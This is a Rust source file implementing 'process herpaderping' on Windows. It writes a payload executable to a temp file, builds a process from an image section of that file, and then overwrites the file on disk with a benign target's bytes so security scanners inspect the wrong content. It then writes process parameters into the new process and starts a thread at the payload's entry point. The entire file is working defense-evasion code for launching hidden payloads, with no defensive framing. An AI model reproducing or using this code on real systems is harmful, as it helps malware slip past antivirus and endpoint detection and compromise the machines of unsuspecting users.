use std::fs::OpenOptions;
use std::io::Write;
use std::ptr::null_mut;

use ntapi::ntmmapi::NtCreateSection;
use ntapi::ntpebteb::PEB;
use ntapi::ntpsapi::{
    NtCreateProcessEx, NtCreateThreadEx, NtQueryInformationProcess, ProcessBasicInformation,
    PROCESS_BASIC_INFORMATION,
};
use ntapi::ntrtl::{
    RtlCreateProcessParametersEx, RtlInitUnicodeString, PRTL_USER_PROCESS_PARAMETERS,
    RTL_USER_PROCESS_PARAMETERS, RTL_USER_PROC_PARAMS_NORMALIZED,
};

use winapi::ctypes::c_void;
use winapi::shared::ntdef::{NT_SUCCESS, UNICODE_STRING};
use winapi::um::errhandlingapi::GetLastError;
use winapi::um::fileapi::{FlushFileBuffers, GetTempFileNameW, SetEndOfFile, WriteFile};
use winapi::um::handleapi::{CloseHandle, INVALID_HANDLE_VALUE};
use winapi::um::processthreadsapi::GetProcessId;
use winapi::um::userenv::CreateEnvironmentBlock;
use winapi::um::winnt::{
    IMAGE_DOS_HEADER, IMAGE_NT_HEADERS64, IMAGE_NT_SIGNATURE, THREAD_ALL_ACCESS,
};

use widestring::U16CString;
use crate::logger::{log_ghost, log_info, log_ok, log_step};

pub fn run_herpaderp(target_path: &str, payload_path: &str) -> Result<(), String> {
    let buffer = std::fs::read(payload_path)
        .map_err(|e| format!("Failed to read payload '{}': {}", payload_path, e))?;
    log_ok(&format!("Payload read: {} bytes", buffer.len()));

    let temp_dir = std::env::temp_dir();
    let dir_temp = U16CString::from_str(
        temp_dir
            .to_str()
            .ok_or_else(|| "Invalid temp dir path".to_string())?,
    )
    .map_err(|e| e.to_string())?;
    let prefix = U16CString::from_str("SP").map_err(|e| e.to_string())?;
    let mut temp_file_name: Vec<u16> = vec![0; 260];

    unsafe {
        let success = GetTempFileNameW(
            dir_temp.as_ptr(),
            prefix.as_ptr(),
            0,
            temp_file_name.as_mut_ptr(),
        );
        if success == 0 {
            return Err(format!("GetTempFileNameW failed: {}", GetLastError()));
        }
    }

    let file_path = String::from_utf16(&temp_file_name)
        .map_err(|e| e.to_string())?
        .trim_matches('\0')
        .to_string();

    log_ghost(&format!("Temp path: {}", file_path));

    create_file_section(
        file_path,
        buffer,
        dir_temp.to_string_lossy().to_string(),
        target_path,
    )
}

fn create_file_section(
    path_temp: String,
    buffer: Vec<u8>,
    dir_temp: String,
    file_path: &str,
) -> Result<(), String> {
    unsafe {
        log_step(1, "Writing payload to temp file");
        let mut destination = OpenOptions::new()
            .write(true)
            .truncate(true)
            .open(&path_temp)
            .map_err(|e| format!("Open temp file failed: {}", e))?;

        destination
            .write_all(&buffer)
            .map_err(|e| format!("Write payload failed: {}", e))?;
        destination
            .flush()
            .map_err(|e| format!("Flush payload failed: {}", e))?;
        drop(destination);

        let path_name = U16CString::from_str(&path_temp).map_err(|e| e.to_string())?;

        let h_file = winapi::um::fileapi::CreateFileW(
            path_name.as_ptr(),
            0x80000000 | 0x40000000,
            0x00000001 | 0x00000002 | 0x00000004,
            null_mut(),
            3,
            0x00000080,
            null_mut(),
        );

        if h_file == INVALID_HANDLE_VALUE {
            return Err(format!("CreateFileW failed: {}", GetLastError()));
        }

        log_step(2, "Creating section from file");
        let mut h_section: *mut c_void = null_mut();
        let status = NtCreateSection(
            &mut h_section,
            0xF001F,
            null_mut(),
            null_mut(),
            0x02,
            0x1000000,
            h_file,
        );

        if !NT_SUCCESS(status) {
            CloseHandle(h_file);
            return Err(format!("NtCreateSection failed: {:#X}", status));
        }

        log_step(3, "Creating process from section");
        let mut h_process: *mut c_void = null_mut();
        let status = NtCreateProcessEx(
            &mut h_process,
            0x000F0000 | 0x00100000 | 0xFFFF,
            null_mut(),
            -1isize as *mut c_void,
            0x00000004,
            h_section,
            null_mut(),
            null_mut(),
            0,
        );

        if !NT_SUCCESS(status) {
            CloseHandle(h_section);
            CloseHandle(h_file);
            return Err(format!("NtCreateProcessEx failed: {:#X}", status));
        }

        let pid = GetProcessId(h_process);
        log_ok(&format!("Process created. PID: {}", pid));

        CloseHandle(h_section);

        log_step(4, "Overwriting file on disk (herpaderp)");
        process_herpaderping(h_file, file_path)?;

        log_step(5, "Initializing process parameters");
        let image_base = init_params(h_process, path_temp.clone(), dir_temp)?;

        let entry_rva = search_entrypoint(&buffer)?;
        let entry_point = (image_base as usize + entry_rva) as *mut c_void;
        log_ghost(&format!(
            "Image base: {:#X}, entry RVA: {:#X}, OEP: {:#X}",
            image_base as usize, entry_rva, entry_point as usize
        ));

        log_step(6, "Creating thread at OEP");
        let mut h_thread: *mut c_void = null_mut();
        let status = NtCreateThreadEx(
            &mut h_thread,
            THREAD_ALL_ACCESS,
            null_mut(),
            h_process,
            entry_point,
            null_mut(),
            0,
            0,
            0,
            0,
            null_mut(),
        );

        if !NT_SUCCESS(status) {
            return Err(format!("NtCreateThreadEx failed: {:#X}", status));
        }

        log_ok("Payload executed via herpaderping");
    }

    Ok(())
}

fn process_herpaderping(h_file: *mut c_void, file_path: &str) -> Result<(), String> {
    let buffer =
        std::fs::read(file_path).map_err(|e| format!("Failed to read target file: {}", e))?;

    let mut bytes_written: u32 = 0;
    let status = unsafe {
        WriteFile(
            h_file,
            buffer.as_ptr() as *const c_void,
            buffer.len() as u32,
            &mut bytes_written,
            null_mut(),
        )
    };

    if status == 0 {
        return Err(format!("WriteFile failed: {}", unsafe { GetLastError() }));
    }

    unsafe {
        if FlushFileBuffers(h_file) == 0 {
            return Err("FlushFileBuffers failed".into());
        }
        if SetEndOfFile(h_file) == 0 {
            return Err("SetEndOfFile failed".into());
        }
    }

    log_ok(&format!("Disk image replaced with {} bytes", bytes_written));
    Ok(())
}

fn init_params(
    h_process: *mut c_void,
    path_temp: String,
    dir_temp: String,
) -> Result<*mut c_void, String> {
    let command_line = path_temp.clone();
    let current_directory = dir_temp;
    let image_path = path_temp;

    let mut user_proc_params: PRTL_USER_PROCESS_PARAMETERS = unsafe { std::mem::zeroed() };
    let mut process_basic_information: PROCESS_BASIC_INFORMATION = unsafe { std::mem::zeroed() };
    let mut peb: PEB = unsafe { std::mem::zeroed() };

    let mut environment = null_mut();
    unsafe {
        CreateEnvironmentBlock(&mut environment, null_mut(), 1);
    }

    let mut u_command_line: UNICODE_STRING = unsafe { std::mem::zeroed() };
    let mut u_current_directory: UNICODE_STRING = unsafe { std::mem::zeroed() };
    let mut u_image_path: UNICODE_STRING = unsafe { std::mem::zeroed() };

    let wide_command: Vec<u16> = command_line.encode_utf16().chain(Some(0)).collect();
    let wide_dir: Vec<u16> = current_directory.encode_utf16().chain(Some(0)).collect();
    let wide_image: Vec<u16> = image_path.encode_utf16().chain(Some(0)).collect();

    unsafe {
        RtlInitUnicodeString(&mut u_command_line, wide_command.as_ptr());
        RtlInitUnicodeString(&mut u_current_directory, wide_dir.as_ptr());
        RtlInitUnicodeString(&mut u_image_path, wide_image.as_ptr());
    }

    let mut status = unsafe {
        RtlCreateProcessParametersEx(
            &mut user_proc_params,
            &mut u_image_path,
            null_mut(),
            &mut u_current_directory,
            &mut u_command_line,
            environment,
            null_mut(),
            null_mut(),
            null_mut(),
            null_mut(),
            RTL_USER_PROC_PARAMS_NORMALIZED,
        )
    };

    if !NT_SUCCESS(status) {
        return Err(format!(
            "RtlCreateProcessParametersEx failed: {:#X}",
            status
        ));
    }

    status = unsafe {
        NtQueryInformationProcess(
            h_process,
            ProcessBasicInformation,
            &mut process_basic_information as *mut _ as *mut c_void,
            std::mem::size_of::<PROCESS_BASIC_INFORMATION>() as u32,
            null_mut(),
        )
    };

    if !NT_SUCCESS(status) {
        return Err(format!("NtQueryInformationProcess failed: {:#X}", status));
    }

    status = unsafe {
        ntapi::ntmmapi::NtReadVirtualMemory(
            h_process,
            process_basic_information.PebBaseAddress as *mut c_void,
            &mut peb as *mut _ as *mut c_void,
            std::mem::size_of::<PEB>(),
            null_mut(),
        )
    };

    if !NT_SUCCESS(status) {
        return Err(format!("NtReadVirtualMemory failed: {:#X}", status));
    }

    log_info(&format!(
        "PEB: {:?}, ImageBase: {:?}",
        process_basic_information.PebBaseAddress, peb.ImageBaseAddress
    ));

    let mut user_proc_base = user_proc_params as usize;
    let mut user_proc_end =
        unsafe { (user_proc_params as usize) + (*user_proc_params).Length as usize };

    unsafe {
        if !(*user_proc_params).Environment.is_null() {
            let env_start = (*user_proc_params).Environment as usize;
            if user_proc_base > env_start {
                user_proc_base = env_start;
            }
            let env_end = env_start + (*user_proc_params).EnvironmentSize;
            if env_end > user_proc_end {
                user_proc_end = env_end;
            }
        }
    }

    let mut size_param = user_proc_end - user_proc_base;
    let mut base_address = user_proc_params as *mut c_void;

    status = unsafe {
        ntapi::ntmmapi::NtAllocateVirtualMemory(
            h_process,
            &mut base_address,
            0,
            &mut size_param,
            0x1000 | 0x2000,
            0x40,
        )
    };

    if !NT_SUCCESS(status) {
        return Err(format!("NtAllocateVirtualMemory failed: {:#X}", status));
    }

    let mut written = 0usize;

    status = unsafe {
        ntapi::ntmmapi::NtWriteVirtualMemory(
            h_process,
            user_proc_params as *mut c_void,
            user_proc_params as *mut c_void,
            (*user_proc_params).Length as usize,
            &mut written,
        )
    };

    if !NT_SUCCESS(status) {
        return Err(format!("NtWriteVirtualMemory[1] failed: {:#X}", status));
    }

    unsafe {
        if !(*user_proc_params).Environment.is_null() {
            status = ntapi::ntmmapi::NtWriteVirtualMemory(
                h_process,
                (*user_proc_params).Environment,
                (*user_proc_params).Environment,
                (*user_proc_params).EnvironmentSize,
                &mut written,
            );
            if !NT_SUCCESS(status) {
                return Err(format!("NtWriteVirtualMemory[2] failed: {:#X}", status));
            }
        }

        let peb_base: *mut PEB = process_basic_information.PebBaseAddress;
        let remote_params =
            &mut (*peb_base).ProcessParameters as *mut *mut RTL_USER_PROCESS_PARAMETERS as *mut c_void;

        status = ntapi::ntmmapi::NtWriteVirtualMemory(
            h_process,
            remote_params,
            &user_proc_params as *const _ as *mut c_void,
            std::mem::size_of::<*mut c_void>(),
            &mut written,
        );

        if !NT_SUCCESS(status) {
            return Err(format!("NtWriteVirtualMemory[3] failed: {:#X}", status));
        }

        Ok(peb.ImageBaseAddress)
    }
}

fn search_entrypoint(buffer: &[u8]) -> Result<usize, String> {
    if buffer.len() < std::mem::size_of::<IMAGE_DOS_HEADER>() {
        return Err("Buffer too small for DOS header".to_string());
    }
    unsafe {
        let dos_header = buffer.as_ptr() as *const IMAGE_DOS_HEADER;
        if (*dos_header).e_magic != 0x5A4D {
            return Err("Invalid DOS signature".to_string());
        }
        let nt_offset = (*dos_header).e_lfanew as usize;
        if buffer.len() < nt_offset + std::mem::size_of::<IMAGE_NT_HEADERS64>() {
            return Err("Buffer too small for NT headers".to_string());
        }
        let nt_header = buffer.as_ptr().add(nt_offset) as *const IMAGE_NT_HEADERS64;
        if (*nt_header).Signature != IMAGE_NT_SIGNATURE {
            return Err("Invalid NT signature".to_string());
        }
        Ok((*nt_header).OptionalHeader.AddressOfEntryPoint as usize)
    }
}